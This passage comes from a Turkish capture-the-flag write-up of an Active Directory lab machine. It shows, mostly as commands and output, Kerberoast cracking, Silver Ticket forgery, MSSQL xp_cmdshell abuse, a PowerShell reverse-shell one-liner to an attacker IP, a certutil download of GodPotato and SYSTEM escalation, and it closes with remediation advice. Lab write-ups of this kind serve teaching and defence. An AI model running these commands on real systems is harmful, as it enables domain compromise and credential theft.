be2829863d6d13ff96d352ad3c50d7d5fd8169cb4170432bdf05d961a0d480ebdcbfa9d1fdd5fd57b70193b8511d:Pegasus60
$krb5tgs$23$*sqlsvc$SCRM.LOCAL$scrm.local\sqlsvc*$41d7d7b7362e0a2467d4bf71535127a2$bfa654c509f33cf73b68fc2efb355b9ea41180c09c3ca782e782a8b341b1dff04b0cced0e778ce68c595dc9929a7fd240e59cb5132916f27c7d75dacec1408accb80a42bdd1ef17bedea23ad308ac00e1444dc4aaa52e810483b23b05613e12d6e4746f86d96b00b628e2f6e291957c53336593cf50606ef3d19a5998ce6cb88e26d34cbb29326099ad4543f2f4ae0463286404a145479eee4274cba7bb8fdde31f872754f7b7d7e5743f065b89fe35d785abd46ec12018f690b7f7f96e6a32a46c0dafda705cee2146852ff48b7d7dc92f1061123b2e3e681cb60ec9a9442b0c974e5531689a0cb74a3a4cc9c5abbb6586caf4039127c6974960dc4d7069d7467536e11f7fc67def2aa18c480543b1e779249443aba70b998440bdf29fd680fd0dbceef1f8784c55d9252350db638067e84b6bf5df4e756e597ca27b54083210922d20ecfcfd54e228a6e1c9af6a11df49e3c0a219f81c04582cf0111f58671fede38da52eaeadaf9e9c39861fdc347f877adb9fa46fe95fc4f3256f5285c54f89672db6595ee2e39e56fc04eb0cbd19638c07e11bc86bc6b93aa70503a224b68372b4fbea794bc7d14bfdf217bbd7ce68a85cbe3ee4ed1e1bb0a7be215e78566348a063855c519e1fde364d3abc2dcae9248ad63e9f407dd712de33d72b65177d04d959a981881f7eac0eecc79e035dcec2c76b4c02719a0642f1ff1954ef604a582ced9db207e99500d370758604fc16b9bf5b165780a959df58dc2c4d27aa3dd013e7e2fd2b904eb3e2b01ed354a4be5a5a70415c44b46119572814b75fe879555e0379138e7ef57829fe2f500fdd5d33687900fa63bb9bcae55ed982c73045caa82d20b4a6c8796624bfaca2e32ea4ad39698c2f7242ea828d621d94c69adb6d96ecbff62097506a2fd829fd5d4e4f3413be9f7eac792815ef223730c857eb353cf4878b2ce9f0758f7e0ccf2d12e9275089dabe0f4a6fc6a673a1b092977c943a4d49c1e0de43397240f5cd4399f3086f26000aa36237d38022568993d5eb21e72d388ecf7e5d375092af26b8a5ba47659996593684568be2edd14953680f2c4d3554d1a89f46ca625e6c8794560a32e7aab81dfa83750a6d2eb94bb30a453af80b3425c249a33791a9c104631dcd50c9f8c0af95013b833f93dfbfc218dc3213bf6e812b24a49ee56e1494239680a3f16f00780a9e80a40741fdd8efddfc80d141bc8b97f74f2a284992133c8fc784e0b5167d4d094af3634d321f7b4bab7c194cb84eede22339e2026791467bb711658c4ec91239f067b65d123d85e58867a15786e473abaa1e163b4fee7423c5246eae7462fd65ad3408af3839f0b96b563cb520fbb609edbae8626ca2ef5f377011b630b979f2d592d899d4456e23681f6285b4f14bf430134085ebe75b83972419be36235d6125965:Pegasus60

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: kerberoast.txt
Time.Started.....: Tue Dec  8 08:17:52 2026 (18 secs)
Time.Estimated...: Tue Dec  8 08:18:10 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  1251.3 kH/s (1.73ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 2/2 (100.00%) Digests (total), 2/2 (100.00%) Digests (new), 2/2 (100.00%) Salts
Progress.........: 21463040/28688770 (74.81%)
Rejected.........: 0/21463040 (0.00%)
Restore.Point....: 10727424/14344385 (74.78%)
Restore.Sub.#01..: Salt:1 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: Petey55 -> Pastillez
Hardware.Mon.#01.: Util: 53%

Started: Tue Dec  8 08:17:45 2026
Stopped: Tue Dec  8 08:18:11 2026
```

**Etki:** `sqlsvc` hesabının gerçek parolası **`Pegasus60`** olarak kırıldı.

---

### 5.8 Bulgu #7 — Domain SID'in Tespiti (Silver Ticket Hazırlığı)

Bir Silver Ticket sahteciliği yapabilmek için hedef domain'in **SID**'ine ihtiyaç var. Bu bilgi, `sqlsvc`'nin kimliğiyle LSA üzerinden sorgulanabilir:

```bash
impacket-lookupsid -k -no-pass scrm.local/sqlsvc@DC1.scrm.local
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Brute forcing SIDs at DC1.scrm.local
[*] StringBinding ncacn_np:DC1.scrm.local[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-2743207045-1827831105-2542523200
500: SCRM\Administrator (SidTypeUser)
501: SCRM\Guest (SidTypeUser)
502: SCRM\krbtgt (SidTypeUser)
...
```

**Not:** Bu adım, sonraki `impacket-ticketer` komutunda kullanılan `-domain-sid` değerinin nereden geldiğini gösteriyor; bu değer olmadan sahte bilet, PAC (Privilege Attribute Certificate) içinde geçerli bir SID taşıyamaz ve hedef servis tarafından reddedilir.

---

### 5.9 Bulgu #8 — Silver Ticket Sahteciliği ile MSSQL Servisinde Administrator'a Yükselme

**Neden Silver Ticket (Golden Ticket değil):** Elimizde yalnızca `sqlsvc`'nin parolası var — `krbtgt` hesabının hash'i yok. Bir **Silver Ticket**, yalnızca **belirli bir servisin** (burada MSSQL) kendi hesabının NT hash'iyle şifrelenir ve o servis, kendi anahtarıyla şifrelenmiş bir bileti KDC'ye danışmadan (PAC doğrulaması çoğu zaman atlanarak) kabul eder. Bu, domain genelinde değil, **tek bir servis için** (MSSQL) ama **istediğimiz herhangi bir kullanıcı kimliğiyle** (burada RID 500, Administrator) erişim sağlıyor.

**Adım 1 — Parolayı NTLM (NT) hash'ine çevir:**

```bash
python3 -c "import hashlib; print(hashlib.new('md4', 'Pegasus60'.encode('utf-16le')).hexdigest())"
```

**Adım 2 — Silver Ticket'ı üret:**

```bash
impacket-ticketer -nthash $(python3 -c "import hashlib; print(hashlib.new('md4', 'Pegasus60'.encode('utf-16le')).hexdigest())") \
  -domain-sid S-1-5-21-2743207045-1827831105-2542523200 \
  -domain scrm.local \
  -spn MSSQLSvc/dc1.scrm.local:1433 \
  -user-id 500 \
  Administrator
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for scrm.local/Administrator
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Signing/Encrypting final ticket
[*] 	PAC_SERVER_CHECKSUM
[*] 	PAC_PRIVSVR_CHECKSUM
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Saving ticket in Administrator.ccache
```

**Adım 3 — Sahte bileti kullan ve MSSQL'e bağlan:**

```bash
export KRB5CCNAME=Administrator.ccache
impacket-mssqlclient -k -no-pass DC1.scrm.local
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC1): Line 1: Changed database context to 'master'.
[*] INFO(DC1): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (SCRM\administrator  dbo@master)>
```

**Etki:** `whoami` niteliğindeki oturum bağlamı artık **`SCRM\administrator`** — ama bu yalnızca MSSQL servisinin bizi öyle sanmasını sağlıyor; işletim sistemi seviyesinde hâlâ `sqlsvc` servis hesabının yetkileriyle sınırlıyız (bkz. §5.11).

---

### 5.10 Bulgu #9 — ScrambleHR Veritabanında İkinci Bir Kimlik Bilgisi Sızıntısı

```sql
SELECT name FROM sys.databases;
```
```text
name
----------
master
tempdb
model
msdb
ScrambleHR
```

```sql
USE ScrambleHR;
```
```text
ENVCHANGE(DATABASE): Old Value: master, New Value: ScrambleHR
INFO(DC1): Line 1: Changed database context to 'ScrambleHR'.
```

```sql
SELECT * FROM INFORMATION_SCHEMA.TABLES;
```
```text
TABLE_CATALOG   TABLE_SCHEMA   TABLE_NAME   TABLE_TYPE
-------------   ------------   ----------   ----------
ScrambleHR      dbo            Employees    b'BASE TABLE'
ScrambleHR      dbo            UserImport   b'BASE TABLE'
ScrambleHR      dbo            Timesheets   b'BASE TABLE'
```

```sql
SELECT * FROM UserImport;
```
```text
LdapUser   LdapPwd             LdapDomain   RefreshInterval   IncludeGroups
--------   -----------------   ----------   ---------------   -------------
MiscSvc    ScrambledEggs9900   scrm.local                90               0
```

**Neden bu kritik:** `UserImport` tablosu, İK yazılımının Active Directory'den kullanıcı senkronize etmek için kullandığı **düz metin LDAP kimlik bilgisini** barındırıyor — tam olarak §5.1'de bulunan "Network Security Changes.pdf" dokümanının bahsettiği (ve önceden bir saldırgan tarafından istismar edilmiş) zafiyet türü. Bu kimlik bilgisi (`MiscSvc:ScrambledEggs9900`) bu testte ayrı bir dal olarak not edildi ancak asıl yetki yükseltme zinciri §5.11'deki yoldan ilerledi.

---

### 5.11 İşletim Sistemi Erişimi: xp_cmdshell Etkinleştirme ve İlk Komut Çalıştırma

MSSQL oturumu üzerinde SCRM\administrator görünse de, işletim sistemi komutu çalıştırmak için `xp_cmdshell` genişletilmiş saklı yordamının etkinleştirilmesi gerekiyor (varsayılan olarak kapalı):

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

```sql
EXEC xp_cmdshell 'whoami';
```
```text
output
-----------
scrm\sqlsvc
NULL
```

**Neden `whoami` "Administrator" değil "sqlsvc" döndürüyor:** `xp_cmdshell`, komutu **MSSQL servisinin çalıştığı Windows hesabı bağlamında** (yani `scrm\sqlsvc`) başlatıyor — Silver Ticket yalnızca SQL Server'ın *giriş kimliğini* sahteledi, işletim sistemi düzeyinde süreç hâlâ gerçek servis hesabının altında çalışıyor.

```sql
EXEC xp_cmdshell 'type C:\Users\Administrator\Desktop\root.txt';
```
```text
output
-----------------
Access is denied.
NULL
```

**Beklenen sonuç:** `sqlsvc`, dosya sistemi düzeyinde `Administrator`'ın masaüstüne erişim izni olmayan sıradan bir servis hesabı — bu yüzden doğrudan flag okunamıyor ve ayrı bir yetki yükseltme adımı (§5.12) gerekiyor.

---

### 5.12 İnteraktif Kabuk: PowerShell Reverse Shell

```sql
EXEC xp_cmdshell 'powershell -c "$client = New-Object System.Net.Sockets.TCPClient(''10.10.14.24'',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + ''PS '' + (pwd).Path + ''> '';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"';
```

```bash
rlwrap nc -lvnp 4444
```
```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.144.119] 64851
whoami
scrm\sqlsvc
PS C:\Windows\system32> cd ../..
PS C:\> dir


    Directory: C:\


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----       03/11/2021     23:44                inetpub
d-----       31/10/2021     21:13                PerfLogs
d-r---       01/06/2022     12:43                Program Files
d-----       03/11/2021     16:50                Program Files (x86)
d-----       01/11/2021     15:21                Shares
d-----       08/11/2021     00:39                Temp
d-r---       05/11/2021     14:56                Users
d-----       08/06/2022     23:39                Windows


PS C:\> cd Users
PS C:\Users> dir


    Directory: C:\Users


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----       05/11/2021     21:28                administrator
d-----       03/11/2021     19:31                miscsvc
d-r---       26/01/2020     17:54                Public
d-----       01/06/2022     14:58                sqlsvc
```

**Etki:** `sqlsvc` bağlamında tam etkileşimli bir PowerShell kabuğu elde edildi. Diğer kullanıcıların (`administrator`, `miscsvc`) dizinleri görülebiliyor ama içerik erişimi dosya sistemi ACL'leriyle kısıtlı.

---

### 5.13 Bulgu #10 — SeImpersonatePrivilege Suistimali ile SYSTEM Yetkisi (GodPotato)

```powershell
whoami /priv
```
```text
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

**Neden `SeImpersonatePrivilege` kritik:** MSSQL gibi hizmet hesapları varsayılan olarak bu ayrıcalığa sahip olur; bu da **"Potato" ailesi** saldırılarının (GodPotato dahil) önünü açar — bir DCOM/RPC bileşeninin SYSTEM token'ının çalınmasına izin verir.

**Adım 1 — Kali'de GodPotato'yu paylaşıma aç:**

```bash
python3 -m http.server 80
```

**Adım 2 — Hedefte indir:**

```powershell
certutil -urlcache -split -f http://10.10.14.24/GodPotato-NET4.exe C:\Windows\Temp\gp.exe
```
```text
****  Online  ****
  0000  ...
  e000
CertUtil: -URLCache command completed successfully.
```

**Adım 3 — GodPotato ile doğrulama:**

```powershell
C:\Windows\Temp\gp.exe -cmd "cmd /c whoami"
```
```text
[*] CombaseModule: 0x140731177172992
[*] DispatchTable: 0x140731179479104
[*] UseProtseqFunction: 0x140731178855632
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\08185224-e64a-4da2-8631-9216a6fc1be9\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00007002-12ac-ffff-09ef-d071483fa19a
[*] DCOM obj OXID: 0x875ee5afa7d4fddf
[*] DCOM obj OID: 0xd6da140b807494b
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 896 Token:0x816  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 5348
nt authority\system
```

**Etki:** `sqlsvc`'nin `SeImpersonatePrivilege` ayrıcalığı GodPotato ile istismar edilerek doğrudan **NT AUTHORITY\SYSTEM** komut çalıştırma yeteneği elde edildi.

---

### 5.14 Root Flag ve User Flag

SYSTEM yetkisiyle her iki dosyaya da artık erişim engeli yok; her flag için GodPotato ayrı ayrı çağrıldı:

```powershell
C:\Windows\Temp\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
```
```text
[*] CombaseModule: 0x140731177172992
[*] DispatchTable: 0x140731179479104
[*] UseProtseqFunction: 0x140731178855632
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\30d0d478-766b-48cd-8d8f-75df065de1d0\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000ec02-0858-ffff-0f29-0ff0a81c1f38
[*] DCOM obj OXID: 0x95654490578297e7
[*] DCOM obj OID: 0x76c9a9b9cd4ddfc7
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 896 Token:0x816  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2884
6b3c6b0e2f2c25566d7e89d87c5a6a24
```

```powershell
C:\Windows\Temp\gp.exe -cmd "cmd /c type C:\Users\miscsvc\Desktop\user.txt"
```
```text
[*] CombaseModule: 0x140731177172992
[*] DispatchTable: 0x140731179479104
[*] UseProtseqFunction: 0x140731178855632
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\6f517ba8-0b8c-45de-84c7-a815dc8034b2\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00005802-132c-ffff-b6f2-ad8b4f79eea7
[*] DCOM obj OXID: 0xdb1c425e240e0383
[*] DCOM obj OID: 0x79ccff8e5c5a804b
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 896 Token:0x816  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4016
1f0bc59b22dfb1d00fcf2aec4b709d5f
```

**Not:** Bu ortamda normal şartlarda `miscsvc`'nin kendi kabuğu üzerinden okunması beklenen User Flag'e de, `sqlsvc` hesabının ACL kısıtlaması nedeniyle ancak SYSTEM yetkisi elde edildikten **sonra** ulaşılabildi — bu yüzden iki flag de aynı aşamada okundu.

**Alternatif Yol (Bilgi Amaçlı):** Bu makinenin diğer kamuya açık writeup'larında, §5.1'de tespit edilen gizemli **4411** portundaki `SCRAMBLECORP_ORDERS_V1.0.3` özel servisinin, `.NET BinaryFormatter` tabanlı güvensiz deserializasyon zafiyeti barındırdığı ve bu yolla doğrudan `miscsvc`/SYSTEM bağlamında kod çalıştırılabildiği belirtiliyor. Bu testte `SeImpersonatePrivilege` + GodPotato yolu zaten daha hızlı sonuç verdiğinden bu alternatif derinlemesine araştırılmadı, ancak savunma ekibinin bu portu da ayrıca değerlendirmesi önerilir (bkz. Remediation #7).

---

## 6. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Web sitesinde sızdırılmış parola sıfırlama politikası | Kullanıcı adı = parola varsayımıyla ilk domain erişimi (`ksimpson`) |
| 2 | NTLM kapalı ama Kerberos enum açık | Kerbrute ile tam kullanıcı listesi keşfi |
| 3 | Kerberoasting'e açık `sqlsvc` SPN'i | Servis hesabı parolasının kırılması |
| 4 | Silver Ticket (yalnızca `sqlsvc` NT hash'i ile) | MSSQL üzerinde `Administrator` kimliğine sahte yükselme |
| 5 | `ScrambleHR` veritabanında düz metin LDAP kimlik bilgisi | `MiscSvc` kimlik bilgisinin sızması |
| 6 | `xp_cmdshell` + `SeImpersonatePrivilege` + GodPotato | NT AUTHORITY\SYSTEM yetkisi (User + Root Flag) |

**Genel Sonuç:** Önceki bir ihlalden sonra alınan "NTLM'i kapatalım" önlemi tek başına iyi niyetli olsa da, altta yatan **zayıf parola politikası, Kerberoasting'e açık servis hesapları ve aşırı ayrıcalıklı MSSQL servis hesabı** düzeltilmediği için saldırgan yalnızca farklı bir protokol (Kerberos) üzerinden aynı sonuca ulaştı.

---

## 7. Remediation / Mitigation Önerileri

1. **Parola Sıfırlama Politikası:** "Parolanızı kullanıcı adınızla aynı yaparız" gibi bir süreç asla kabul edilebilir değildir; self-servis parola sıfırlama sistemi devreye alınana kadar, destek hattı rastgele, tek seferlik geçici parolalar üretmeli ve ilk girişte değişim zorunlu kılınmalı.
2. **Kerberos Pre-Authentication Enumeration'a Karşı Önlem:** Kerbrute tarzı kullanıcı adı numaralandırmasını tamamen engellemek mümkün olmasa da, anormal sayıda AS-REQ hatası üreten kaynak IP'ler için izleme/alarm (Event ID 4768 başarısızlıkları) kurulmalı.
3. **Servis Hesabı Parola Gücü ve Kerberoasting Savunması:** `sqlsvc` gibi SPN'li servis hesapları için uzun (25+ karakter), rastgele parolalar veya mümkünse **gMSA (Group Managed Service Account)** kullanılmalı; bu, Kerberoasting'i pratik olarak imkânsız hale getirir.
4. **MSSQL Servis Hesabı Yetkilerinin Kısıtlanması:** SQL Server servis hesabı, işletim sistemi üzerinde yalnızca ihtiyaç duyduğu minimum haklarla çalıştırılmalı; `SeImpersonatePrivilege` kaldırılamıyorsa (SQL Server'ın bazı bileşenleri için gerekli olabilir), Windows'un güncel yamaları ve EDR/Defender ASR kurallarıyla Potato ailesi araçlarına karşı ek koruma sağlanmalı.
5. **xp_cmdshell Devre Dışı Bırakılmalı:** Üretim ortamlarında `xp_cmdshell` ihtiyaç olmadıkça kapalı tutulmalı; açık kalması gerekiyorsa erişimi yalnızca belirli, denetlenen hesaplarla sınırlandırılmalı ve her çağrısı loglanmalı.
6. **Veritabanında Düz Metin Kimlik Bilgisi:** `UserImport` tablosundaki gibi LDAP senkronizasyon kimlik bilgileri asla düz metin saklanmamalı; bir secrets manager veya en azından şifrelenmiş bir yapılandırma deposu kullanılmalı.
7. **Bilinmeyen Özel Servisin (4411) Denetlenmesi:** `SCRAMBLECORP_ORDERS_V1.0.3` protokolünü konuşan özel uygulama, güvenlik ekibi tarafından ayrıca incelenmeli; özellikle .NET tabanlıysa `BinaryFormatter`, `NetDataContractSerializer` gibi güvensiz deserileştirme API'lerinin kullanılmadığından emin olunmalı.

---

## 8. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `kerbrute`, `impacket-getTGT`, `impacket-GetUserSPNs`, `impacket-lookupsid`, `impacket-ticketer`, `impacket-mssqlclient`, `hashcat`, `rlwrap`/`nc`, `certutil`, `GodPotato-NET4.exe`

### B. Flags

**User Flag:** `1f0bc59b22dfb1d00fcf2aec4b709d5f`
**Root Flag:** `6b3c6b0e2f2c25566d7e89d87c5a6a24`
